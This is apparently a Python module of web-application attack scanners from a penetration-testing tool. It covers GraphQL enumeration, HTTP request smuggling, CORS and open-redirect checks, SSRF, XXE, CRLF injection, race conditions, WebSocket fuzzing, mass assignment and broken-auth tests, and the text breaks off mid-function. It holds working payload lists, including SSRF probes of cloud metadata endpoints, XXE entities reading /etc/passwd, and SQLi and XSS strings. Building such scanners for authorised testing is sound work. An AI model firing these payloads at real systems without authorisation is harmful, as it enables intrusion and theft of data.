"""Web / application-layer attack scanners (split from advanced.py)."""
from gui.engine._core import *  # noqa: F401,F403


# ---------------------------------------------------------------------------
# GraphQL field enumeration (when introspection is disabled)
# ---------------------------------------------------------------------------
GRAPHQL_FIELD_GUESSES = [
    "user", "users", "me", "viewer", "currentUser", "profile", "profiles",
    "account", "accounts", "node", "nodes", "search", "find", "get", "list",
    "all", "admin", "adminUsers", "session", "sessions", "token", "auth",
    "login", "register", "products", "items", "orders", "transactions",
    "posts", "articles", "comments", "messages", "files", "uploads",
    "settings", "config", "configuration", "internal", "debug", "test",
    "secrets", "keys", "credentials", "permissions", "roles", "groups",
]


def graphql_field_enum(url: str, log: Logger) -> dict:
    """When introspection is OFF, brute-force common field names against
    the queryType and report which ones the server *recognizes*."""
    import requests
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    log(f"[*] GraphQL field enum on {url} "
        f"({len(GRAPHQL_FIELD_GUESSES)} guesses)", "cyan")

    found: list[str] = []
    sess = requests.Session()
    sess.headers.update(merge_auth({"Content-Type": "application/json"}))
    sess.cookies.update(auth_cookies())

    for field in GRAPHQL_FIELD_GUESSES:
        if _should_stop():
            break
        # Empty selection set -> server complains about a *specific* field if
        # the field doesn't exist, but with a parser/validator error for the
        # missing subselection if it *does* exist on a non-leaf type.
        query = {"query": "{ " + field + " }"}
        try:
            resp = sess.post(url, json=query, timeout=REQUEST_TIMEOUT)
        except requests.RequestException:
            continue
        try:
            data = resp.json()
        except ValueError:
            continue
        errors = data.get("errors") or []
        text = " ".join(str(e.get("message", "")).lower() for e in errors)
        # Heuristic: "must have a selection of subfields" / "Field ... is
        # missing" -> the field exists. "Cannot query field" -> it doesn't.
        if not errors and data.get("data") is not None:
            found.append(field)
            log(f"[+] {field}: returned data", "ok")
        elif "selection of subfields" in text or "must have a selection" in text:
            found.append(field)
            log(f"[+] {field}: exists (object type)", "ok")
        elif "field" in text and "not found" not in text and "unknown" not in text \
                and "cannot query" not in text:
            log(f"  {field}: ambiguous — {text[:80]}", "muted")

    log(f"[*] {len(found)} probable field(s)", "cyan")
    sess.close()
    return {"found": found}


# ---------------------------------------------------------------------------
# HTTP request smuggling detector
# ---------------------------------------------------------------------------
def http_smuggling_detect(url: str, log: Logger) -> dict:
    """Probe for CL.TE / TE.CL desync via a malformed Transfer-Encoding."""
    import socket as _socket
    import ssl
    from urllib.parse import urlparse

    parsed = urlparse(url if url.startswith(("http://", "https://"))
                      else "http://" + url)
    host = parsed.hostname or ""
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    path = parsed.path or "/"
    if parsed.query:
        path = f"{path}?{parsed.query}"

    if not host:
        log("[-] Invalid URL", "err"); return {}

    log(f"[*] HTTP smuggling probe {host}:{port}{path}", "cyan")

    findings: dict = {"host": host, "port": port, "results": []}

    # CL.TE probe — frontend uses Content-Length, backend uses Transfer-Encoding
    cl_te = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "Content-Length: 6\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        "0\r\n"
        "\r\n"
        "G"
    )
    # TE.CL probe — frontend uses Transfer-Encoding, backend uses Content-Length
    te_cl = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "Content-Length: 4\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        "5e\r\n"
        "x" * 94 + "\r\n"
        "0\r\n"
        "\r\n"
    )
    # TE.TE — obfuscated TE headers
    te_te = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "Content-Length: 4\r\n"
        "Transfer-Encoding: chunked\r\n"
        "Transfer-Encoding: identity\r\n"
        "\r\n"
        "5c\r\n"
        "x" * 92 + "\r\n"
        "0\r\n"
        "\r\n"
    )

    for name, payload in (("CL.TE", cl_te), ("TE.CL", te_cl),
                          ("TE.TE (dup TE header)", te_te)):
        if _should_stop():
            break
        try:
            raw_sock = _socket.create_connection((host, port), timeout=REQUEST_TIMEOUT)
            sock = raw_sock
            try:
                if parsed.scheme == "https":
                    ctx = ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = ssl.CERT_NONE
                    sock = ctx.wrap_socket(raw_sock, server_hostname=host)
                sock.sendall(payload.encode())
                sock.settimeout(8)
                data = b""
                try:
                    while True:
                        chunk = sock.recv(4096)
                        if not chunk:
                            break
                        data += chunk
                        if len(data) > 16384:
                            break
                except (TimeoutError, _socket.timeout):
                    pass
            finally:
                sock.close()
                if sock is not raw_sock:
                    try:
                        raw_sock.close()
                    except OSError:
                        pass  # SSLSocket.close() already closed underlying fd
        except OSError as exc:
            log(f"  {name}: connection error {exc}", "muted")
            findings["results"].append({"variant": name, "error": str(exc)})
            continue

        text = data.decode("utf-8", errors="replace")
        first_line = text.split("\r\n", 1)[0] if text else "(no response)"
        # Heuristics: 400/408/501 with "ambiguous" / "invalid Transfer-Encoding"
        # or a hung response indicates the server treated the request oddly.
        suspicious = (
            "400" in first_line
            and any(s in text.lower()
                    for s in ("transfer-encoding", "ambiguous",
                              "invalid", "smuggling"))
        )
        tag = "warn" if suspicious else "info"
        log(f"  {name}: {first_line}", tag)
        findings["results"].append({"variant": name, "first_line": first_line,
                                    "suspicious": suspicious})

    if not any(r.get("suspicious") for r in findings["results"]):
        log("[+] No obvious smuggling indicator detected (single-pass probe).",
            "ok")
    else:
        log("[!] Suspicious response patterns — manual review required.",
            "warn")
    return findings


# ---------------------------------------------------------------------------
# CORS misconfiguration tester
# ---------------------------------------------------------------------------
def cors_test(url: str, log: Logger) -> dict:
    """Probe a URL with various Origin headers; report risky reflections."""
    import requests
    from urllib.parse import urlparse
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    cache_key = f"cors:{url}"
    cached = cache_get(cache_key)
    if cached is not None:
        log("[*] Returning cached CORS result", "cyan")
        return cached
    parsed = urlparse(url)
    origins = [
        "https://evil.com",
        f"https://{parsed.hostname}.evil.com",
        "null",
        f"http://attacker.{parsed.hostname}",
        "https://" + (parsed.hostname or "") + ".attacker.io",
    ]
    findings: list[dict] = []
    log(f"[*] CORS test {url}", "cyan")
    for origin in origins:
        if _should_stop():
            break
        try:
            resp = _retry(requests.get, url, timeout=REQUEST_TIMEOUT,
                          headers=merge_auth({"Origin": origin}),
                          cookies=auth_cookies() or None)
        except requests.RequestException as exc:
            log(f"  [-] {origin}: {exc}", "muted")
            continue
        acao = resp.headers.get("Access-Control-Allow-Origin")
        acac = resp.headers.get("Access-Control-Allow-Credentials")
        info = _analyze_cors(parsed.hostname, origin, acao, acac)
        tag = "err" if info["risky"] else "info"
        log(f"  Origin={origin}  ACAO={acao}  ACAC={acac}  "
            f"{' / '.join(info['notes'])}", tag)
        findings.append(info)
    risky_n = sum(1 for f in findings if f.get("risky"))
    log(f"[*] {risky_n} risky configuration(s) detected", "warn" if risky_n else "ok")
    result = {"findings": findings}
    session_set("last_cors_result", result)
    cache_set(cache_key, result)
    return result


# ---------------------------------------------------------------------------
# Open redirect tester
# ---------------------------------------------------------------------------
def open_redirect_test(url: str, log: Logger) -> list[tuple[str, str]]:
    """Try redirect-style payloads in each query parameter."""
    import requests
    from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse
    parsed = urlparse(url)
    params = dict(parse_qsl(parsed.query))
    if not params:
        log("[-] URL has no query parameters to test.", "err")
        return []
    payloads = [
        "https://evil.example.com",
        "//evil.example.com",
        "/\\evil.example.com",
        "https:%2f%2fevil.example.com",
        "https://example.com@evil.example.com",
    ]
    findings: list[tuple[str, str]] = []
    sess = requests.Session()
    sess.headers.update(merge_auth())
    sess.cookies.update(auth_cookies())
    for param in params:
        if _should_stop():
            break
        log(f"[*] Testing parameter: {param}", "cyan")
        for p in payloads:
            mut = dict(params); mut[param] = p
            test_url = urlunparse(parsed._replace(query=urlencode(mut)))
            try:
                resp = sess.get(test_url, timeout=REQUEST_TIMEOUT, allow_redirects=False)
            except requests.RequestException:
                continue
            loc = resp.headers.get("Location", "")
            if loc and ("evil.example.com" in loc):
                findings.append((param, p))
                log(f"[+] Redirect to attacker domain via {param}={p}  Location={loc}",
                    "err")
    if not findings:
        log("[+] No open-redirect indicator found", "ok")
    sess.close()
    session_set("last_open_redirect", findings)
    return findings


# ---------------------------------------------------------------------------
# WAF detection
# WAF_SIGNATURES and the matcher (_match_waf) live in _core so the sync path
# here and the async twin (waf_detect_async) share one implementation.
# ---------------------------------------------------------------------------
def waf_detect(url: str, log: Logger) -> list[str]:
    """Send a baseline + a noisy probe and try to fingerprint the WAF."""
    import requests
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    try:
        baseline = requests.get(url, timeout=REQUEST_TIMEOUT,
                                headers=merge_auth(), cookies=auth_cookies() or None,
                                allow_redirects=True)
        noisy = requests.get(
            url + "?id=1' OR 1=1--&xss=<script>alert(1)</script>",
            timeout=REQUEST_TIMEOUT,
            headers=merge_auth(), cookies=auth_cookies() or None,
            allow_redirects=True,
        )
    except requests.RequestException as exc:
        log(f"[-] {exc}", "err"); return []

    detected: set[str] = set()
    for resp in (baseline, noisy):
        headers_str = "\n".join(f"{k.lower()}: {v}" for k, v in resp.headers.items())
        cookies_str = "\n".join(c.name + "=" for c in resp.cookies)
        server = resp.headers.get("Server", "").lower()
        body = (resp.text or "")[:50000]
        detected |= _match_waf(headers_str, cookies_str, server, body)

    if noisy.status_code in (403, 406, 429, 501) and baseline.status_code == 200:
        detected.add(f"Generic WAF (blocked noisy request: HTTP {noisy.status_code})")

    if detected:
        for name in sorted(detected):
            log(f"[+] WAF detected: {name}", "ok")
    else:
        log("[!] No WAF signature matched", "warn")
    return sorted(detected)


# ---------------------------------------------------------------------------
# GraphQL introspection tester
# ---------------------------------------------------------------------------
def graphql_introspect(url: str, log: Logger) -> dict:
    """POST an introspection query; report whether it's enabled."""
    import requests
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    query = {
        "query": "query IntrospectionQuery {__schema {types {name kind} "
                 "queryType {name} mutationType {name} subscriptionType {name}}}"
    }
    log(f"[*] GraphQL introspection POST {url}", "cyan")
    try:
        resp = requests.post(url, json=query, timeout=REQUEST_TIMEOUT,
                             headers=merge_auth({"Content-Type": "application/json"}),
                             cookies=auth_cookies() or None)
    except requests.RequestException as exc:
        log(f"[-] {exc}", "err"); return {}
    if resp.status_code >= 400:
        log(f"[!] HTTP {resp.status_code}  introspection probably disabled",
            "warn")
        return {"enabled": False, "status": resp.status_code}
    try:
        data = resp.json()
    except ValueError:
        log("[-] Non-JSON response", "err")
        return {"enabled": False, "status": resp.status_code}
    schema = (data.get("data") or {}).get("__schema")
    if not schema:
        log("[!] No __schema in response — introspection blocked", "warn")
        return {"enabled": False, "status": resp.status_code}
    types = schema.get("types") or []
    log(f"[+] Introspection ENABLED — {len(types)} types exposed", "err")
    log(f"  queryType:        {(schema.get('queryType') or {}).get('name')}",
        "info")
    log(f"  mutationType:     {(schema.get('mutationType') or {}).get('name')}",
        "info")
    log(f"  subscriptionType: {(schema.get('subscriptionType') or {}).get('name')}",
        "info")
    sample = ", ".join(sorted({t["name"] for t in types
                               if not t["name"].startswith("__")})[:15])
    log(f"  types (sample):   {sample}{'...' if len(types) > 15 else ''}",
        "info")
    return {"enabled": True, "types": len(types), "schema": schema}


# ---------------------------------------------------------------------------
# HTTP repeater (defined later — leave the original)
# ---------------------------------------------------------------------------
def http_repeat(method: str, url: str, headers_text: str, body: str,
                log: Logger) -> dict:
    """Send one HTTP request; print the response status + headers + body preview."""
    import requests
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    headers: dict[str, str] = {"User-Agent": random_ua()}
    for line in (headers_text or "").splitlines():
        line = line.strip()
        if not line or ":" not in line:
            continue
        k, v = line.split(":", 1)
        headers[k.strip()] = v.strip()

    method = (method or "GET").upper()
    log(f"[*] {method} {url}", "cyan")
    try:
        resp = requests.request(
            method, url, headers=headers,
            data=body.encode("utf-8") if body else None,
            timeout=15, allow_redirects=False,
        )
    except requests.RequestException as exc:
        log(f"[-] {exc}", "err"); return {}

    log(f"[+] HTTP {resp.status_code}  {resp.reason}", "ok")
    log("  ─── Response headers ───", "muted")
    for k, v in resp.headers.items():
        log(f"  {k}: {v}", "info")
    log(f"  ─── Body ({len(resp.content)} bytes) ───", "muted")
    text = resp.text
    preview = "\n".join(text.splitlines()[:80])
    for line in preview.splitlines():
        log(f"  {line}", "info")
    if len(text.splitlines()) > 80:
        log(f"  ... +{len(text.splitlines()) - 80} more lines", "muted")
    return {
        "status": resp.status_code, "reason": resp.reason,
        "headers": dict(resp.headers), "body": text,
    }


# ===========================================================================
# PHASE 9 — 30 Advanced Penetration Testing Tools
# ===========================================================================


# ---------------------------------------------------------------------------
# 1. SSRF Scanner
# ---------------------------------------------------------------------------
SSRF_PAYLOADS = [
    "http://127.0.0.1",
    "http://localhost",
    "http://[::1]",
    "http://169.254.169.254/latest/meta-data/",
    "http://0x7f000001",
    "http://2130706433",
    "http://017700000001",
    "file:///etc/passwd",
    "file:///c:/windows/win.ini",
    "gopher://127.0.0.1:25/",
    "dict://127.0.0.1:11211/stat",
    "http://0.0.0.0",
    "http://localtest.me",
    "http://spoofed.burpcollaborator.net",
]


def ssrf_scan(url: str, param: str, log: Logger) -> list[dict]:
    """Test a URL parameter for SSRF by injecting internal-network payloads."""
    import requests
    from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    parsed = urlparse(url)
    params = dict(parse_qsl(parsed.query))

    if param and param not in params:
        params[param] = ""

    target_param = param or next(iter(params), None)
    if not target_param:
        log("[-] No parameter to test. Supply ?param=value in URL or specify param name.", "err")
        return []

    log(f"[*] SSRF scan on {url} — parameter: {target_param}", "cyan")
    findings: list[dict] = []
    sess = requests.Session()
    sess.headers.update(merge_auth())
    sess.cookies.update(auth_cookies())

    # Get baseline
    try:
        baseline = sess.get(url, timeout=REQUEST_TIMEOUT)
        baseline_len = len(baseline.content)
        baseline_time = baseline.elapsed.total_seconds()
    except requests.RequestException as exc:
        log(f"[-] Baseline request failed: {exc}", "err")
        return []

    for payload in SSRF_PAYLOADS:
        if _should_stop():
            break
        mut = dict(params)
        mut[target_param] = payload
        test_url = urlunparse(parsed._replace(query=urlencode(mut)))
        try:
            start = time.time()
            resp = sess.get(test_url, timeout=REQUEST_TIMEOUT, allow_redirects=False)
            elapsed = time.time() - start
        except requests.RequestException:
            continue

        # Heuristics: different response size, interesting content, or time delta
        indicators = []
        if abs(len(resp.content) - baseline_len) > 200:
            indicators.append("size_diff")
        if elapsed > baseline_time + 3:
            indicators.append("time_delay")
        # Content markers
        body = resp.text[:5000].lower()
        for marker in ("root:", "ami-id", "meta-data", "[extensions]",
                       "win.ini", "compute", "localhost"):
            if marker in body:
                indicators.append(f"content:{marker}")

        if indicators:
            log(f"[+] {payload} → HTTP {resp.status_code} | {', '.join(indicators)}", "err")
            findings.append({"payload": payload, "status": resp.status_code,
                             "indicators": indicators})
        else:
            log(f"  {payload} → HTTP {resp.status_code} (benign)", "muted")

    log(f"[*] {len(findings)} potential SSRF indicator(s)", "warn" if findings else "ok")
    sess.close()
    session_set("last_ssrf_result", findings)
    return findings


# ---------------------------------------------------------------------------
# 2. XXE Injection Tester
# ---------------------------------------------------------------------------
XXE_PAYLOADS = [
    # Classic file read
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
     '<root>&xxe;</root>'),
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>'
     '<root>&xxe;</root>'),
    # Parameter entity OOB
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM '
     '"http://localhost:0/xxe-test">%xxe;]><root/>'),
    # Billion laughs (DoS detection)
    ('<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol">'
     '<!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">]>'
     '<root>&lol2;</root>'),
]


def xxe_test(url: str, log: Logger) -> list[dict]:
    """Send XXE payloads to an endpoint that accepts XML."""
    import requests
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    log(f"[*] XXE injection test on {url}", "cyan")
    findings: list[dict] = []

    for i, payload in enumerate(XXE_PAYLOADS, 1):
        if _should_stop():
            break
        try:
            resp = requests.post(url, data=payload, timeout=REQUEST_TIMEOUT,
                                 headers=merge_auth({"Content-Type": "application/xml"}),
                                 cookies=auth_cookies() or None)
        except requests.RequestException as exc:
            log(f"  Payload {i}: connection error — {exc}", "muted")
            continue

        body = resp.text[:5000].lower()
        indicators = []
        for marker in ("root:", "[extensions]", "win.ini", "passwd",
                       "lol", "xml parsing error", "entity"):
            if marker in body:
                indicators.append(marker)
        if resp.status_code == 200 and indicators:
            log(f"[+] Payload {i}: HTTP {resp.status_code} — {', '.join(indicators)}", "err")
            findings.append({"payload_idx": i, "status": resp.status_code,
                             "indicators": indicators, "preview": resp.text[:300]})
        else:
            log(f"  Payload {i}: HTTP {resp.status_code} — no indicators", "muted")

    log(f"[*] {len(findings)} XXE indicator(s) found", "warn" if findings else "ok")
    return findings


# ---------------------------------------------------------------------------
# 3. CRLF Injection Tester
# ---------------------------------------------------------------------------
CRLF_PAYLOADS = [
    "%0d%0aInjected-Header: PENETRATOR",
    "%0aInjected-Header: PENETRATOR",
    "%0d%0a%0d%0a<script>alert(1)</script>",
    "\\r\\nInjected-Header: PENETRATOR",
    "%E5%98%8A%E5%98%8DInjected-Header: PENETRATOR",  # Unicode CRLF
]


def crlf_test(url: str, log: Logger) -> list[dict]:
    """Test URL parameters for CRLF injection (header injection)."""
    import requests
    from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    parsed = urlparse(url)
    params = dict(parse_qsl(parsed.query))
    if not params:
        log("[-] URL has no query parameters to test.", "err")
        return []

    log(f"[*] CRLF injection test on {url}", "cyan")
    findings: list[dict] = []
    sess = requests.Session()
    sess.headers.update(merge_auth())
    sess.cookies.update(auth_cookies())

    for param_name in params:
        if _should_stop():
            break
        for payload in CRLF_PAYLOADS:
            if _should_stop():
                break
            mut = dict(params)
            mut[param_name] = params[param_name] + payload
            test_url = urlunparse(parsed._replace(query=urlencode(mut, safe="")))
            try:
                resp = sess.get(test_url, timeout=REQUEST_TIMEOUT, allow_redirects=False)
            except requests.RequestException:
                continue
            # Check if our injected header appeared
            if "injected-header" in "\n".join(
                f"{k}: {v}" for k, v in resp.headers.items()
            ).lower():
                log(f"[+] CRLF via {param_name} — header injected!", "err")
                findings.append({"param": param_name, "payload": payload,
                                 "type": "header_injection"})
            elif "<script>" in resp.text and "alert(1)" in resp.text:
                log(f"[+] CRLF→XSS via {param_name}!", "err")
                findings.append({"param": param_name, "payload": payload,
                                 "type": "crlf_to_xss"})

    if not findings:
        log("[+] No CRLF injection detected", "ok")
    sess.close()
    return findings


# ---------------------------------------------------------------------------
# 4. Race Condition Tester
# ---------------------------------------------------------------------------
def race_condition_test(url: str, method: str, body: str, count: int,
                        log: Logger) -> dict:
    """Send N concurrent identical requests to detect TOCTOU race conditions."""
    import requests
    from concurrent.futures import ThreadPoolExecutor, as_completed

    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    method = (method or "POST").upper()
    count = max(2, min(200, count))
    log(f"[*] Race condition test: {count}× {method} {url}", "cyan")

    sess = requests.Session()
    sess.headers.update(merge_auth(
        {"Content-Type": "application/x-www-form-urlencoded"}))
    sess.cookies.update(auth_cookies())

    results: list[dict] = []

    def fire(_):
        """Send one concurrent request and return the result dict."""
        try:
            resp = sess.request(method, url,
                                data=body.encode() if body else None,
                                timeout=15, allow_redirects=False)
            return {"status": resp.status_code, "length": len(resp.content),
                    "snippet": resp.text[:200]}
        except requests.RequestException as exc:
            return {"status": 0, "error": str(exc)}

    with ThreadPoolExecutor(max_workers=count) as pool:
        futures = [pool.submit(fire, i) for i in range(count)]
        for fut in as_completed(futures):
            if _should_stop():
                for p in futures:
                    p.cancel()
                break
            results.append(fut.result())

    # Analyze variance
    statuses = [r["status"] for r in results]
    lengths = [r.get("length", 0) for r in results]
    unique_statuses = set(statuses)
    unique_lengths = len(set(lengths))

    log(f"[*] Responses: {len(results)} received", "info")
    log(f"  Status codes: {dict((s, statuses.count(s)) for s in unique_statuses)}", "info")
    log(f"  Unique body lengths: {unique_lengths}", "info")

    suspicious = unique_lengths > 2 or len(unique_statuses) > 1
    if suspicious:
        log("[!] Response variance detected — possible race condition", "warn")
    else:
        log("[+] Responses are consistent — no obvious race", "ok")

    sess.close()
    return {"total": len(results), "unique_statuses": list(unique_statuses),
            "unique_lengths": unique_lengths, "suspicious": suspicious,
            "results": results[:10]}


# ---------------------------------------------------------------------------
# 5. WebSocket Fuzzer
# ---------------------------------------------------------------------------
WS_FUZZ_PAYLOADS = [
    "<script>alert(1)</script>",
    "' OR '1'='1",
    "{{7*7}}",
    "${7*7}",
    "../../../etc/passwd",
    "A" * 10000,
    '{"__proto__":{"admin":true}}',
    "null",
    "-1",
    '{"query":"mutation{deleteAll}"}',
]


def websocket_fuzz(url: str, log: Logger) -> list[dict]:
    """Connect to a WebSocket endpoint and send fuzz payloads."""
    try:
        import websocket
    except ImportError:
        log("[-] websocket-client not installed. Run: pip install websocket-client", "err")
        return []

    if not url.startswith(("ws://", "wss://")):
        # Strip http(s):// prefix properly, then prepend ws://
        for prefix in ("https://", "http://"):
            if url.startswith(prefix):
                url = url[len(prefix):]
                break
        url = "ws://" + url
    log(f"[*] WebSocket fuzz on {url} ({len(WS_FUZZ_PAYLOADS)} payloads)", "cyan")
    findings: list[dict] = []

    try:
        ws = websocket.create_connection(url, timeout=REQUEST_TIMEOUT)
    except Exception as exc:
        log(f"[-] Connection failed: {exc}", "err")
        return []

    for payload in WS_FUZZ_PAYLOADS:
        if _should_stop():
            break
        try:
            ws.send(payload)
            ws.settimeout(3)
            resp = ws.recv()
        except Exception as exc:
            log(f"  [-] {exc}", "muted")
            resp = ""
        indicators = []
        resp_lower = resp.lower() if resp else ""
        if "error" in resp_lower or "exception" in resp_lower:
            indicators.append("error_leak")
        if "sql" in resp_lower or "syntax" in resp_lower:
            indicators.append("sqli_hint")
        if payload in resp:
            indicators.append("reflected")
        if len(resp) > 5000:
            indicators.append("large_response")

        if indicators:
            log(f"[+] Payload '{payload[:40]}' → {', '.join(indicators)}", "warn")
            findings.append({"payload": payload, "response": resp[:300],
                             "indicators": indicators})
        else:
            log(f"  '{payload[:40]}' → {len(resp)} bytes", "muted")

    try:
        ws.close()
    except Exception as exc:
        log(f"  [-] {exc}", "muted")
    log(f"[*] {len(findings)} interesting response(s)", "warn" if findings else "ok")
    return findings


# ---------------------------------------------------------------------------
# 11. Swagger / OpenAPI Discovery
# ---------------------------------------------------------------------------
SWAGGER_PATHS = [
    "swagger.json", "swagger/v1/swagger.json", "swagger/v2/swagger.json",
    "api-docs", "api-docs.json", "v2/api-docs", "v3/api-docs",
    "openapi.json", "openapi.yaml", "openapi/v3/api-docs",
    "api/swagger.json", "api/openapi.json", "api/docs",
    "docs", "docs/api", "redoc", "graphql/schema",
    "_api/swagger.json", "api/v1/docs", "api/v2/docs",
    "swagger-ui.html", "swagger-resources",
    "actuator", "actuator/env", "actuator/health",
    ".well-known/openapi.yaml",
]


def swagger_discovery(url: str, log: Logger) -> list[dict]:
    """Brute-force common API documentation paths."""
    import requests
    from urllib.parse import urljoin

    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    url = url.rstrip("/") + "/"
    log(f"[*] Swagger/OpenAPI discovery on {url} ({len(SWAGGER_PATHS)} paths)", "cyan")
    found: list[dict] = []
    sess = requests.Session()
    sess.headers.update(merge_auth())
    sess.cookies.update(auth_cookies())

    for path in SWAGGER_PATHS:
        if _should_stop():
            break
        target = urljoin(url, path)
        try:
            resp = sess.get(target, timeout=REQUEST_TIMEOUT, allow_redirects=True)
        except requests.RequestException:
            continue
        if resp.status_code == 200:
            ct = resp.headers.get("Content-Type", "")
            body_preview = resp.text[:500]
            is_api_doc = any(k in body_preview.lower() for k in
                            ("swagger", "openapi", "paths", "info", "endpoints",
                             "actuator", "schemas"))
            if is_api_doc or "json" in ct or "yaml" in ct:
                log(f"[+] {target} [{resp.status_code}] — API doc detected!", "err")
                found.append({"url": target, "content_type": ct,
                              "preview": body_preview[:200]})
            else:
                log(f"  {target} [{resp.status_code}] — not API doc", "muted")

    log(f"[*] {len(found)} API documentation endpoint(s) found", "warn" if found else "ok")
    sess.close()
    return found


# ---------------------------------------------------------------------------
# 12. Broken Auth Tester (IDOR / Missing Auth)
# ---------------------------------------------------------------------------
def broken_auth_test(url: str, valid_token: str, log: Logger) -> dict:
    """Test an endpoint for broken authentication:
    - No token
    - Invalid token
    - Different user's token (if provided)
    """
    import requests
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    log(f"[*] Broken auth test on {url}", "cyan")
    results: dict = {"url": url, "tests": []}
    sess = requests.Session()
    sess.headers.update({"User-Agent": random_ua()})

    # Test 1: No auth
    try:
        resp = sess.get(url, timeout=REQUEST_TIMEOUT)
        no_auth = {"test": "no_token", "status": resp.status_code,
                   "length": len(resp.content)}
        if resp.status_code == 200:
            log("[!] No auth → HTTP 200 (possible broken auth!)", "err")
            no_auth["vulnerable"] = True
        else:
            log(f"  No auth → HTTP {resp.status_code}", "info")
            no_auth["vulnerable"] = False
        results["tests"].append(no_auth)
    except requests.RequestException as exc:
        log(f"[-] {exc}", "err")

    # Test 2: Invalid token
    for header_name in ("Authorization", "X-API-Key", "Cookie"):
        if _should_stop():
            break
        try:
            resp = sess.get(url, timeout=REQUEST_TIMEOUT,
                            headers={header_name: "invalid_token_12345"})
            test = {"test": f"invalid_{header_name}", "status": resp.status_code,
                    "length": len(resp.content)}
            if resp.status_code == 200:
                log(f"[!] Invalid {header_name} → HTTP 200 (broken auth!)", "err")
                test["vulnerable"] = True
            else:
                log(f"  Invalid {header_name} → HTTP {resp.status_code}", "info")
                test["vulnerable"] = False
            results["tests"].append(test)
        except requests.RequestException:
            pass

    # Test 3: With valid token (baseline)
    if valid_token:
        try:
            resp = sess.get(url, timeout=REQUEST_TIMEOUT,
                            headers={"Authorization": f"Bearer {valid_token}"})
            log(f"  Valid token → HTTP {resp.status_code} ({len(resp.content)} bytes)", "info")
            results["baseline"] = {"status": resp.status_code,
                                   "length": len(resp.content)}
        except requests.RequestException:
            pass

    vuln_count = sum(1 for t in results["tests"] if t.get("vulnerable"))
    log(f"[*] {vuln_count} broken auth indicator(s)", "warn" if vuln_count else "ok")
    sess.close()
    return results


# ---------------------------------------------------------------------------
# 13. Mass Assignment Scanner
# ---------------------------------------------------------------------------
MASS_ASSIGN_FIELDS = [
    "role", "admin", "isAdmin", "is_admin", "is_superuser", "superuser",
    "verified", "is_verified", "email_verified", "active", "is_active",
    "permissions", "privilege", "level", "group", "groups", "scope",
    "type", "user_type", "account_type", "tier", "plan", "credit",
    "balance", "discount", "free_trial", "approved", "status",
]


def mass_assignment_test(url: str, method: str, base_body: str,
                         log: Logger) -> list[dict]:
    """Send extra fields (role=admin etc.) and check if they're accepted."""
    import requests
    import json

    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    method = (method or "POST").upper()
    log(f"[*] Mass assignment test on {url} ({len(MASS_ASSIGN_FIELDS)} fields)", "cyan")
    findings: list[dict] = []

    # Parse base body as JSON if possible
    try:
        body_dict = json.loads(base_body) if base_body else {}
        is_json = True
    except (json.JSONDecodeError, TypeError):
        body_dict = {}
        is_json = False

    sess = requests.Session()
    sess.headers.update(merge_auth())
    sess.cookies.update(auth_cookies())

    # Baseline request
    try:
        if is_json:
            sess.headers["Content-Type"] = "application/json"
            baseline = sess.request(method, url, json=body_dict, timeout=REQUEST_TIMEOUT)
        else:
            baseline = sess.request(method, url, data=base_body or "", timeout=REQUEST_TIMEOUT)
        baseline_status = baseline.status_code
        baseline_len = len(baseline.content)
    except requests.RequestException as exc:
        log(f"[-] Baseline failed: {exc}", "err")
        return []

    log(f"  Baseline: HTTP {baseline_status} ({baseline_len} bytes)", "info")

    for field in MASS_ASSIGN_FIELDS:
        if _should_stop():
            break
        test_body = dict(body_dict)
        test_body[field] = True  # or "admin"

        try:
            if is_json:
                resp = sess.request(method, url, json=test_body, timeout=REQUEST_TIMEOUT)
            else:
                resp = sess.request(method, url, data=test_body, timeout=REQUEST_TIMEOUT)
        except requests.RequestException:
            continue

        # If server accepts the extra field without error
        if resp.status_code in (200, 201, 204):
            # Check if response differs from baseline
            if abs(len(resp.content) - baseline_len) > 50 or \
               resp.status_code != baseline_status:
                log(f"[+] Field '{field}' accepted with different response!", "err")
                findings.append({"field": field, "status": resp.status_code,
                                 "diff_len": len(resp.content) - baseline_len})
            else:
                log(f"  '{field}' — accepted but same response", "muted")
        elif resp.status_code == 422:
            log(f"  '{field}' — validation error (field recognized?)", "warn")
            findings.append({"field": field, "status": 422, "note": "recognized"})

    log(f"[*] {len(findings)} potential mass-assignment field(s)", "warn" if findings else "ok")
    sess.close()
    return findings


# ---------------------------------------------------------------------------
# 14. Rate Limit Tester
# ---------------------------------------------------------------------------
def rate_limit_test(url: str, count: int, log: Logger) -> dict:
    """Send N rapid requests and detect if rate limiting is applied."""
    import requests
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    count = max(10, min(500, count))
    log(f"[*] Rate limit test: {count} requests to {url}", "cyan")

    sess = requests.Session()
    sess.headers.update(merge_auth())
    sess.cookies.update(auth_cookies())

    statuses: list[int] = []
    blocked_at: int | None = None

    for i in range(count):
        if _should_stop():
            break
        try:
            resp = sess.get(url, timeout=REQUEST_TIMEOUT)
